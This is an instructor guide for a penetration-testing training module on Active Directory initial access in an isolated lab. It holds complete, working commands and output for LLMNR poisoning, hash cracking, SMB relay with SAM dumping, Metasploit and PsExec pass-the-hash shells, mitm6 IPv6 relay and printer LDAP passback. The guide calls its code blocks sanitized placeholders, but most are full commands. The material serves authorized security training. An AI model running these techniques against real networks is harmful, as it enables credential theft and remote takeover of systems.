---
id: M06-INSTRUCTOR
title: M06 Instructor Guide
type: instructor-guide
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-08-28
tags: [active-directory, initial-access, instructor-guide, lab-03]
module: M06
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-28
---

# M06 Instructor Guide

## Instructor Intent

Deliver M06 as a fast, practical, technique-comparison module. Students are encountering Active Directory initial access for the first time, so the instructional priority is not deep tool mastery. The priority is to connect a normal enterprise condition to the abused behavior, execute the approved LAB-03 workflow, preserve evidence, and stop at the correct operational boundary.

Students work individually. Each student operates a local LAB-03 instance from the course-standard bare-metal Kali source system. Pairing is not the normal execution model.

The instructor guide intentionally includes execution-position code blocks. These blocks are sanitized placeholders, not complete commands. Populate them only from the controlled instructor command pack for the active LAB-03 build.

## Instructor Preparation

Before delivery, confirm with backend operators that each student system has a working LAB-03 baseline snapshot and that the lab is disconnected from the Internet.

Validate the following M06 conditions on the delivery build:

- source system is bare-metal Kali on the approved host-only LAB-03 network;
- no student starts with domain credentials;
- LLMNR is enabled in the LAB-03 image;
- `heisenberg` and `capncook` are available and joined to `lospollos.local`;
- `capncook` is relay eligible for the SMB relay exercise;
- account relationships required by the SMB relay and shell exercises match the active instructor pack;
- IPv6 state supports the controlled mitm6 workflow;
- the printer simulation is reachable at `10.10.10.50:8080`;
- the printer VM is a Debian Samba/Winbind domain-member server;
- the printer passback workflow performs the intentionally unencrypted LDAP simple-bind behavior defined for LAB-03;
- local per-student evidence directories are available; and
- fallback outputs exist for every method family.

## Required Environment State

| Area              | Required state                                                       | Instructor validation                                             |
| ----------------- | -------------------------------------------------------------------- | ----------------------------------------------------------------- |
| Scope             | LAB-03 only, host-only lab network, no Internet                      | Confirm with backend operator and opening safety gate             |
| Source system     | Bare-metal Kali                                                      | Student visual confirmation and network check                     |
| Starting identity | No initial domain credential                                         | Explain corporate exception as context only                       |
| LLMNR             | Enabled                                                              | Confirm before capture block                                      |
| SMB relay         | Designated workstation target eligible; signing state known          | Use approved target list and evidence                             |
| Shell access      | Credential/hash material and target rights match the active lab pack | Validate before execution                                         |
| IPv6              | mitm6 workflow supported; run window controlled                      | Time-box and monitor closely                                      |
| Printer passback  | Debian/Samba/Winbind printer simulation at `10.10.10.50:8080`        | Confirm web interface and LDAP-bind behavior                      |
| Reset             | Baseline snapshot available                                          | Backend operator control, normally end of day or controlled break |

## Safety and Authorization Script

State before the first practical activity:

> [!important] Lab only environment
> This module uses techniques that only belong inside the assigned LAB-03 environment. Do not run these listeners, relays, shell workflows, or IPv6 activity outside your isolated lab. Start only when instructed. Stop immediately if the target, interface, address range, credential, or observed system is not the one assigned for this module.

Reinforce before IPv6:

> [!warning] IPv6 activity
> IPv6 activity can disrupt name resolution and authentication behavior. We run it only for a short instructor-controlled window and only in your local lab. Stop when directed even if the output looks interesting.

## Time-Boxed Delivery Flow

| Segment | Nominal duration | Method | Instructor action | Student activity |
|---|---:|---|---|---|
| Opening context and safety gate | 10 min | discussion | Confirm no initial credential start state, source system, scope, evidence path, and stop conditions | Prepare evidence directory and confirm assigned lab state |
| LLMNR poisoning and cracking | 30 min | demo then individual practice | Explain fallback name resolution, demonstrate capture, trigger event, classify material, crack, and discuss mitigations | Execute approved placeholder steps, preserve capture/crack evidence, explain result |
| SMB relay | 35 min | demo then individual practice | Explain capture versus relay, target eligibility, signing, admin relationship, and outputs | Validate target eligibility, execute relay path, record output and interpretation |
| Gaining shell access | 40 min | rapid demos and guided practice | Show password/hash distinctions across Metasploit and PsExec, keep depth shallow | Execute shell paths, run minimal identity check, stop |
| IPv6 attacks | 35 min | controlled timed practical | Explain DHCPv6/DNS takeover concept, start short window, trigger event, interpret output, stop services | Execute only within directed window, record evidence, stop and await cleanup direction |
| Passback attacks | 25 min | demo then individual practice | Walk printer settings, controlled listener, test bind, and credential exposure concept | Execute the approved passback workflow and record output category |
| Initial attack strategy | 25 min | decision exercise | Build decision tree from observed conditions and mitigations | Complete strategy notes and explain method order |
| Readiness and handoff | 10 min | check and debrief | Verify evidence, M07 handoff, cleanup status, and remediation | Finalize compact evidence report and handoff note |

## Delivery Sequence and Instructor Runbook

### 1. Opening context

Explain the starting condition: the student has a source system on the internal network, is not domain joined, and has no domain credential. Mention that some corporate engagements provide a low-privilege account; this course does not use that as the normal start state.

Ask three quick checks:

1. What is the approved source system?
2. What is the target environment?
3. What must happen if a system outside LAB-03 appears in output?

Expected answers:

```text
Approved source system: bare-metal Kali
Approved target environment: assigned local LAB-03 instance only
Unexpected system, interface, target, domain, or credential: stop and call instructor
```

Instructor action before practical execution:

```text
Confirm: LAB-03 host-only network is active
Confirm: no Internet access is available inside the lab
Confirm: baseline snapshot exists for the student laptop
Confirm: student evidence directory is prepared locally on Kali
Confirm: student understands stop-work triggers
```

### 2. LLMNR poisoning and cracking

Teaching emphasis:

- LLMNR is Link-Local Multicast Name Resolution.
- It is a local-link fallback when conventional DNS resolution fails.
- NBT-NS is related awareness, not a second required practical.
- Responder is used conceptually to answer approved fallback name-resolution traffic and receive authentication attempts.
- The captured material is not automatically a reusable plaintext password.
- The laboratory password is intentionally recoverable; failure to crack indicates a material workflow problem requiring remediation.

Instructor demo flow:

```text
Step 1: explain the Responder help/options view
Step 2: start the approved Responder listener for LAB-03
Step 3: trigger the approved authentication event by sign-in or reboot as directed
Step 4: classify the captured material
Step 5: perform the approved cracking workflow
Step 6: verify that the expected recoverable result is obtained
Step 7: stop or reset the listener as directed
```

Show the option/help block first:

```bash
responder -h
```

Briefly explain only the options needed for the active lab build: approved interface selection, protocol responder behavior, output handling, and why the listener must remain inside LAB-03.

Run the approved capture listener:

```bash
sudo responder -I eth1 -dP
```

- `-d` - Enable DHCPv4 poisoning. Injects WPAD in DHCP
- `-P` - Force proxy authentication. Highly effective. (can't  use with -w)


After the instructor-directed reboot trigger, login and navigate to `\\<responder-ip>`, validate the expected capture category:

```text
<SNIP>
[SMB] NTLMv2-SSP Client   : 10.10.10.20
[SMB] NTLMv2-SSP Username : LOSPOLLOS\w.white
[SMB] NTLMv2-SSP Hash     : w.white::LOSPOLLOS:1e771ca8684a5a1d:6F504DB7BA26DE9E44E22F9D0BAD42DE:01010000000000008093B2DCC936DD0163FE5C237C4EC0D40000000002000800390050004C00370001001E00570049004E002D005A0048004B0054004C004D004E00430051005600540004003400570049004E002D005A0048004B0054004C004D004E0043005100560054002E00390050004C0037002E004C004F00430041004C0003001400390050004C0037002E004C004F00430041004C0005001400390050004C0037002E004C004F00430041004C00070008008093B2DCC936DD010600040002000000080030003000000000000000010000000020000065EAE162F05F8FB74DD97A7EC795E77A466DC2722E20F71B94FDBBA5D88335C40A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E00310030002E00310030002E0031000000000000000000
<SNIP>
```

Save hash to file and carack the captured material using the controlled lab workflow:

```bash
hashcat -m 5600 w.white.hash /usr/share/wordlists/rockyout.txt -O
```

Validate recovered output:

```text
<SNIP>
W.WHITE::LOSPOLLOS:1e771ca8684a5a1d:6f504db7ba26de9e44e22f9d0bad42de:01010000000000008093b2dcc936dd0163fe5c237c4ec0d40000000002000800390050004c00370001001e00570049004e002d005a0048004b0054004c004d004e00430051005600540004003400570049004e002d005a0048004b0054004c004d004e0043005100560054002e00390050004c0037002e004c004f00430041004c0003001400390050004c0037002e004c004f00430041004c0005001400390050004c0037002e004c004f00430041004c00070008008093b2dcc936dd010600040002000000080030003000000000000000010000000020000065eae162f05f8fb74dd97a7ec795e77a466dc2722e20f71b94fdbba5d88335c40a0010000000000000000000000000000000000009001e0063006900660073002f00310030002e00310030002e00310030002e0031000000000000000000:Password1
<SNIP>
```

Student execution is required. Students repeat the same sequence individually in their local lab instance.

Expected evidence:

- approved interface and lab context;
- capture event;
- captured material classification;
- cracking attempt and recovered result;
- mitigation note.

Common remediation:

| Symptom | Likely cause | Instructor action |
|---|---|---|
| No capture | Wrong interface, trigger not performed, LLMNR state issue | Reconfirm interface and directed trigger |
| Wrong material classification | Student calls NetNTLMv2 a stored NT hash | Re-teach capture versus stored hash distinction |
| Cracking fails | Wrong input format, wrong mode, incomplete capture, wrong wordlist | Use fallback output, then correct workflow |
| Student wants to keep listener running | Scope misunderstanding | Stop activity and restate time-bounded authorization |

Mitigation discussion checkpoint:

```text
Mitigation points:
disable LLMNR where operationally feasible;
address NBT-NS where present;
improve DNS hygiene;
require strong passwords;
monitor poisoning indicators;
use network controls appropriate to the environment.
```

Transition: “We have capture and offline recovery. Relay is different: we use the authentication attempt directly against another eligible service.”

### 3. SMB relay

Teaching emphasis:

- Capture and relay are separate workflows.
- Relay requires an incoming authentication event and an eligible destination.
- Target eligibility must be validated; it is not inferred from a host being online.
- SMB signing state matters and must be validated in the current lab state.
- The relayed identity must have the rights needed for the selected outcome.
- `heisenberg` and `capncook` provide a clear source/target distinction for the lab.

Instructor demo flow:

```text
Step 1: identify relay-eligible SMB targets
Step 2: configure Responder so the relay tool, not Responder, handles selected services
Step 3: prepare target list from the approved LAB-03 target
Step 4: start Responder in relay-compatible mode
Step 5: start the relay workflow
Step 6: trigger authentication by instructed sign-in or reboot event
Step 7: interpret protected-data output, command output, and interactive mode as applicable
Step 8: stop tooling and preserve evidence
```

Identify an eligible host:

```bash
nmap -Pn -p445 --script smb2-security-mode 10.10.10.0/24
```

- looking for `Message signing enabled but not required`

Save targets into a `targets.txt` file - you need both `heisenberg` and `capncook` running in order to relay from one to another.

Use this configuration in `/etc/responder/Responder.conf` before relay execution:

```text
SMB      = Off
HTTP     = Off
DCERPC   = Off
WINRM    = Off
LDAP     = Off
SQL      = Off
```

Explain that the configuration prevents service-handler conflicts and supports the relay workflow selected for LAB-03.

Run the approved Responder mode:

```bash
sudo responder -I eth1 -dP
```

Start the approved relay workflow:

```bash
sudo impacket-ntlmrelayx -tf target.txt -smb2support
```

After the directed authentication event, validate the expected output category:

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Protocol Client SMB loaded..
[*] Protocol Client DCSYNC loaded..
[*] Protocol Client MSSQL loaded..
[*] Protocol Client SMTP loaded..
[*] Protocol Client RPC loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client IMAPS loaded..
[*] Protocol Client IMAP loaded..
[*] Protocol Client WINRMS loaded..
[*] Running in relay mode to hosts in targetfile
[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Setting up WCF Server on port 9389
[*] Setting up WinRM (HTTP) Server on port 5985
[*] Setting up RAW Server on port 6666
[*] Setting up WinRMS (HTTPS) Server on port 5986
[*] Setting up RPC Server on port 135
[*] Multirelay enabled

[*] Servers started, waiting for connections
[*] (SMB): Received connection from LOSPOLLOS/w.white at HEISENBERG, connection will be relayed after re-authentication
[]
[*] (SMB): Connection from LOSPOLLOS/W.WHITE@10.10.10.20 controlled, attacking target smb://10.10.10.20
[-] (SMB): Authenticating against smb://10.10.10.20 as LOSPOLLOS/W.WHITE FAILED
[*] (SMB): Received connection from LOSPOLLOS/w.white at HEISENBERG, connection will be relayed after re-authentication
[ParseResult(scheme='smb', netloc='LOSPOLLOS\\W.WHITE@10.10.10.20', path='', params='', query='', fragment='')]
[*] (SMB): Connection from LOSPOLLOS/W.WHITE@10.10.10.20 controlled, attacking target smb://10.10.10.30
[*] (SMB): Authenticating connection from LOSPOLLOS/W.WHITE@10.10.10.20 against smb://10.10.10.30 SUCCEED [1]
[*] All targets processed!
[*] (SMB): Connection from LOSPOLLOS/W.WHITE@10.10.10.20 controlled, but there are no more targets left!
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Service RemoteRegistry is in stopped state
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Service RemoteRegistry is disabled, enabling it
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Starting service RemoteRegistry
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Target system bootKey: 0x72a944d33d158a02a1f2f04ef0628ecb
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:078cac7f753d1a9cd34b6e237a481a32:::
j.pinkman:1001:aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b:::
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Done dumping SAM hashes for host: 10.10.10.30
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Stopping service RemoteRegistry
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Restoring the disabled state for service RemoteRegistry
```

Interactive mode is student-replicable when time allows:

```text
sudo impacket-ntlmrelayx -tf target.txt -smb2support -i
```

Validate the interactive-shell indicator:

```text
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Started interactive SMB client shell via TCP on 127.0.0.1:11000
```

Bind to the interactive connection only as directed:

```bash
nc 127.0.0.1 11000
```

Validate basic interactive behavior without turning the activity into enumeration:

```text
Type help for list of commands
# help

 open {host,port=445} - opens a SMB connection against the target host/port
 reconnect - reconnect connection, useful for broken pipes & interrupted sessions
 login {domain/username,passwd} - logs into the current SMB connection, no parameters for NULL connection. If no password specified, it'll be prompted
 kerberos_login {domain/username,passwd} - logs into the current SMB connection using Kerberos. If no password specified, it'll be prompted. Use the DNS resolvable domain name
 login_hash {domain/username,lmhash:nthash} - logs into the current SMB connection using the password hashes
 logoff - logs off
 shares - list available shares
 use {sharename} - connect to an specific share
 cd {path} - changes the current directory to {path}
 lcd {path} - changes the current local directory to {path}
 pwd - shows current remote directory
 password - changes the user password, the new password will be prompted for input
 ls {wildcard} - lists all the files in the current directory
 lls {dirname} - lists all the files on the local filesystem.
 tree {filepath} - recursively lists all files in folder and sub folders
 rm {file} - removes the selected file
 mkdir {dirname} - creates the directory under the current path
 rmdir {dirname} - removes the directory under the current path
 put {filename} - uploads the filename into the current path
 get {filename} - downloads the filename from the current path
 mget {mask} - downloads all files from the current directory matching the provided mask
 cat {filename} - reads the filename from the current path
 mount {target,path} - creates a mount point from {path} to {target} (admin required)
 umount {path} - removes the mount point at {path} without deleting the directory (admin required)
 list_snapshots {path} - lists the vss snapshots for the specified path
 info - returns NetrServerInfo main results
 who - returns the sessions currently connected at the target host (admin required)
 close - closes the current SMB Session
 exit - terminates the server process (and this session)
```

Command-execution proof is the priority if the block must be compressed:

```bash
sudo impacket-ntlmrelayx -tf target.txt -smb2support -c whoami
```

Validate expected command output:

```text
[*] smb://LOSPOLLOS/W.WHITE@10.10.10.30 [1] -> Executed specified command on host: 10.10.10.30
nt authority\system

```

Student execution is required after the instructor demonstration. If pacing collapses, prioritize the command-execution proof and convert the interactive client branch into an instructor-only demonstration.

Expected evidence:

- approved relay target;
- eligibility reasoning;
- Responder relay-compatible state;
- relay tool placeholder reference;
- event trigger;
- relay result;
- success/failure interpretation;
- mitigation note.

Misconceptions to correct:

- “Relay means I cracked the password.”
- “Any machine with SMB can be relayed to.”
- “Domain user equals local administrator.”
- “A failed relay means the tool is broken.”

Mitigation discussion checkpoint:

```text
Mitigation points: enforce SMB signing where appropriate; reduce or remove NTLM where operationally feasible; avoid broad local-admin reuse; apply account tiering; monitor relay indicators; validate target state rather than relying on default assumptions.
```

Restore configuration in `/etc/responder/Responder.conf` after relay execution:

```text
SMB      = On
HTTP     = On
DCERPC   = On
WINRM    = On
LDAP     = On
SQL      = On
```

Transition: “Relay can produce an outcome. Separate from relay, an operator may use already approved credentials or authentication material to request remote execution.”

### 4. Gaining shell access

Teaching emphasis:

- Shell access is not the beginning of free exploration.
- The module validates access and then stops.
- Password and hash material are not the same credential form.
- Metasploit and PsExec represent different operating models and artifacts.
- PsExec, WMIExec, SMBExec, and Evil-WinRM are not interchangeable; service exposure, authentication method, permissions, firewall state, and host controls drive method selection.

Instructor demo flow:

```text
Step 1: explain target and credential prerequisites
Step 2: demonstrate Metasploit with password
Step 3: demonstrate Metasploit with hash material
Step 4: show shallow session handling in Metasploit
Step 5: demonstrate PsExec with password
Step 6: demonstrate PsExec with hash material
Step 7: confirm only minimal identity context
Step 8: stop before enumeration
```

Metasploit with password:

```text
msfconsole

msf > use exploit/windows/smb/psexec
msf exploit(windows/smb/psexec) > set payload windows/x64/meterpreter/reverse_tcp
msf exploit(windows/smb/psexec) > set RHOSTS 10.10.10.20
msf exploit(windows/smb/psexec) > set smbdomain lospollos.local
msf exploit(windows/smb/psexec) > set smbuser w.white
msf exploit(windows/smb/psexec) > set smbpass Password1
msf exploit(windows/smb/psexec) > set LHOST 10.10.10.1

run
```

Metasploit with hash, using local administrator hash:

```text
msf exploit(windows/smb/psexec) > set smbuser administrator
msf exploit(windows/smb/psexec) > unset smbdomain
set smbpass aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f

run
```

Metasploit session handling, demonstrated shallowly:

```text
msf exploit(windows/smb/psexec) > run
[*] Started reverse TCP handler on 10.10.10.1:4444
[*] 10.10.10.20:445 - Connecting to the server...
[*] 10.10.10.20:445 - Authenticating to 10.10.10.20:445 as user 'administrator'...
[*] 10.10.10.20:445 - Selecting PowerShell target
[*] 10.10.10.20:445 - Executing the payload...
[+] 10.10.10.20:445 - Service start timed out, OK if running a command or non-service executable...
[*] Sending stage (255674 bytes) to 10.10.10.20
[*] Meterpreter session 4 opened (10.10.10.1:4444 -> 10.10.10.20:52343) at 2026-08-28 03:48:04 -0400

meterpreter > background
[*] Backgrounding session 4...
msf exploit(windows/smb/psexec) > sessions

Active sessions
===============

  Id  Name  Type                     Information                       Connection
  --  ----  ----                     -----------                       ----------
  2         meterpreter x64/windows                                    10.10.10.1:4444 -> 10.10.10.20:52338 (10.10.10.20)
  3         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ HEISENBERG  10.10.10.1:4444 -> 10.10.10.20:52340 (10.10.10.20)
  4         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ HEISENBERG  10.10.10.1:4444 -> 10.10.10.20:52343 (10.10.10.20)

msf exploit(windows/smb/psexec) > sessions 4
[*] Starting interaction with 4...

meterpreter >

```

PsExec with password:

```text
impacket-psexec lospollos.local/w.white:Password1@10.10.10.20
```

PsExec with hash:

```text
impacket-psexec administrator@10.10.10.20 -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

Student execution should cover all four shallow paths where the lab is functioning. Keep the workflow small. The required validation is only the approved minimal identity/host/privilege confirmation. Do not allow directory browsing, credential inspection, broader enumeration, persistence, or lateral movement.

Instructor comparison prompt:

```text
Compare: Metasploit password path, Metasploit hash path, PsExec password path, PsExec hash path, Evil-WinRM comparison-only path, WMIExec/SMBExec reference-only fallback paths.
Decision factors: exposed service, credential form, administrative rights, firewall state, endpoint controls, expected artifacts, and evidence needs.
```

Expected evidence:

- selected method and credential form;
- target and identity context;
- minimal shell validation;
- stop-condition statement.

Transition: “The first three families rely on IPv4-adjacent name resolution, SMB, or direct credential use. Windows environments may also expose a path through IPv6 behavior even when the organization thinks it is IPv4-only.”

### 5. IPv6 attacks

Teaching emphasis:

- Windows systems can use IPv6 even when the organization primarily operates IPv4.
- mitm6 is used conceptually to respond to DHCPv6 behavior and influence DNS configuration in the isolated lab.
- This is a form of controlled relay path and is reliable enough to be disruptive.
- It runs only in short sprints under instructor control.
- The lab can include domain modification as a wow-effect demonstration; backend operators restore snapshots at the end of the day or controlled break.
- Analysis of directory output belongs to M07.

Instructor demo flow:

```text
Step 1: restate disruption risk and time window
Step 2: start the approved relay support workflow
Step 3: start mitm6 in the approved LAB-03 scope
Step 4: trigger authentication by directed reboot or sign-in
Step 5: observe relay and artifact output
Step 6: optionally show bounded domain-modification output when authorized
Step 7: stop services immediately when directed
Step 8: record whether baseline snapshot restoration is needed
```

Start the approved relay support workflow:

```bash
sudo impacket-ntlmrelayx -6 -t ldaps://10.10.10.10 -wh fakewpad.lospollos.local -l lootme
```

Start mitm6 only inside the instructor-controlled time window:

```bash
sudo mitm6 -d lospollos.local -i eth1
```

Validate directory-artifact location where applicable:

```bash
ls lootme
domain_computers_by_os.html  domain_computers.json  domain_groups.json  domain_policy.json  domain_trusts.json          domain_users.html
domain_computers.grep        domain_groups.grep     domain_policy.grep  domain_trusts.grep  domain_users_by_group.html  domain_users.json
domain_computers.html        domain_groups.html     domain_policy.html  domain_trusts.html  domain_users.grep
```

Student execution is required. Each student works only in their own local lab, so cross-student collision is not expected. Keep the active window short, normally five minutes or less unless the rangemaster approves a different value.

Expected evidence:

- start and stop time;
- approved relay placeholder;
- mitm6 placeholder;
- trigger event;
- output category;
- directory artifact presence where applicable;
- any domain-modification output where instructor authorized;
- cleanup or snapshot-restoration status.

Stop immediately if the student sees unexpected hosts, unexpected domains, or effects outside assigned LAB-03.

Mitigation discussion checkpoint:

```text
Mitigation points: do not use blanket IPv6 disablement as the default enterprise answer; control DHCPv6 and router advertisements; address WPAD where relevant; enforce LDAP signing and channel binding where appropriate; protect privileged accounts; monitor for rogue IPv6 DNS behavior.
```

Transition: “The final vector shifts from Windows protocol fallback to application and device credential handling.”

### 6. Passback printer

Teaching emphasis:

- Passback abuses how a device or application stores and tests credentials for another service.
- The LAB-03 printer simulation is a Debian Samba/Winbind domain-member server at `10.10.10.50:8080`.
- The printer uses `svc_printer` and intentionally performs an unencrypted LDAP simple bind in the lab.
- Students change only the approved LDAP destination field as directed by the instructor.
- The result teaches device/service-account hygiene, not broad web exploitation.

Instructor demo flow:

```text
Step 1: browse to the approved printer web interface
Step 2: explain the LDAP configuration fields without exploring unrelated settings
Step 3: start the approved listener
Step 4: change only the approved LDAP destination field
Step 5: trigger the test bind
Step 6: observe the expected credential-exposure output category
Step 7: restore the printer setting or confirm snapshot-based restoration path
```

Start the approved listener:

```bash
sudo responder -I eth1 -dP
```

Validate the expected output category after pressing the test-bind control:

```text
[+] Listening for events...
[LDAP] Cleartext Client   : 10.10.10.50
[LDAP] Cleartext Username : svc_printer@lospollos.local
[LDAP] Cleartext Password : $$$$$ramazan0123
```

Student execution is required after instructor demonstration.

Expected evidence:

- printer web interface context;
- controlled listener placeholder;
- test-bind action;
- credential-exposure output category;
- mitigation note.

Do not allow exploration of unrelated printer controls or general web testing.

Mitigation discussion checkpoint:

```text
Mitigation points: remove default credentials; protect management interfaces; avoid cleartext LDAP binds; use TLS and certificate validation where appropriate; restrict service-account rights; monitor device configuration changes; segment printer and IoT management paths.
```

Transition: “Now turn the six families into a selection model.”

### 7. Initial attack strategy

Use a whiteboard or slide with the following decision sequence:

```text
1. Confirm scope and source system.
2. Identify what authentication behavior the environment may generate.
3. Prefer the least-disruptive valid method.
4. Validate prerequisites before execution.
5. Choose capture, crack, relay, credential use, IPv6, or passback intentionally.
6. Record evidence and stop at the M06 boundary.
7. Hand off to M07 only with a clear foothold or uncertainty statement.
```

Mention scans, web interfaces, OSINT, default credentials, and password spraying only as possible information sources or later authorized decisions. Do not turn them into M06 execution paths.

Strategy exercise prompt:

```text
Given: no initial domain credential, known LAB-03 scope, available Windows workstations, a domain controller, and a printer service.
Decide: which condition must be validated before choosing LLMNR capture, cracking, SMB relay, shell access, IPv6 relay, or passback.
Output: one chosen first method, one fallback method, one stop condition, one M07 handoff statement.
```

## Method Classification

| Method family | Classification | Delivery expectation |
|---|---|---|
| LLMNR poisoning and capture | Required core | Instructor demo, then individual execution |
| Offline cracking of captured material | Required core | Instructor demo, then individual execution; successful crack expected |
| SMB relay normal workflow | Required core | Instructor demo, then individual execution |
| SMB relay command proof | Required core | Prioritize if time compresses relay options |
| SMB relay interactive client | Optional expansion / student-replicable | Include when time and lab state support it |
| Metasploit with password | Required core | Shallow execution or guided replication |
| Metasploit with hash | Required core | Shallow execution or guided replication |
| PsExec with password | Required core | Shallow execution |
| PsExec with hash | Required core | Shallow execution |
| Metasploit session handling | Required demonstration | Students may try; not assessed |
| Evil-WinRM comparison | Required demonstration | Comparison only unless LAB-03 later enables WinRM |
| WMIExec and SMBExec | Reference only | Mention as fallback classes, not practical branches |
| IPv6 mitm6 workflow | Required core | Short controlled individual execution |
| IPv6 domain-modification output | Required demonstration / lab-supported wow effect | Allowed only as instructor-directed bounded outcome |
| Passback printer | Required core | Instructor demo, then individual execution |
| Password spraying and OSINT | Reference only | Mention as possible sources, not execution paths |
| Post-compromise enumeration | Excluded | M07 owns this activity |

## Evidence Standard

Each student submits one compact M06 evidence report with referenced raw artifacts. The report must demonstrate:

- source system and LAB-03 context;
- technique attempted;
- prerequisite validation;
- placeholder step reference or sanitized workflow reference;
- result category;
- identity and privilege where a shell is obtained;
- mitigation or failure interpretation;
- stop-condition compliance;
- cleanup or snapshot-restoration note; and
- M07 handoff statement.

Students must not expose unnecessary credential values in reports. When credential recovery is part of the exercise, record enough to prove success according to instructor direction without spreading secrets into unrelated files.

## Fallback Content

Prepare fallback outputs for:

- LLMNR capture;
- cracking success;
- SMB relay target eligibility;
- SMB relay protected-data output;
- SMB relay command proof;
- SMB interactive client banner;
- Metasploit password/hash session;
- PsExec password/hash session;
- mitm6 relay and directory artifact;
- IPv6 domain-modification output where delivered;
- printer passback output.

Fallback output must be labeled as fallback and must not be used to hide a correctable student workflow failure. Use it to maintain pacing, then remediate the failed prerequisite.

## Compression Plan

Under time pressure:

1. Keep opening safety, LLMNR capture/crack, SMB relay, one shell path, IPv6 concept/practical, passback concept, and final strategy.
2. Convert SMB interactive client to instructor demonstration.
3. Convert one Metasploit or PsExec alternate credential form to demonstration.
4. Reduce mitigation discussion to the technique-specific top control plus one operational tradeoff.
5. Do not remove evidence, stop conditions, or M07 handoff.

## Remediation Plan

A student requires immediate remediation if they:

- targets a non-LAB-03 system;
- cannot distinguish capture, cracking, relay, and shell access;
- fails to crack the deliberately recoverable laboratory password;
- cannot explain why SMB signing changes relay eligibility;
- continues IPv6 or poisoning activity after the stop instruction;
- begins enumeration after obtaining a shell; or
- cannot produce the minimum evidence and M07 handoff note.

## End-of-Module Decision

Mark the student ready for M07 when:

- required practical outcomes are complete or instructor-approved fallback/remediation has produced equivalent interpretation;
- one foothold or authentication outcome is validated;
- the student stops at the M06 boundary;
- evidence is sufficient; and
- the student can state what M07 owns next.
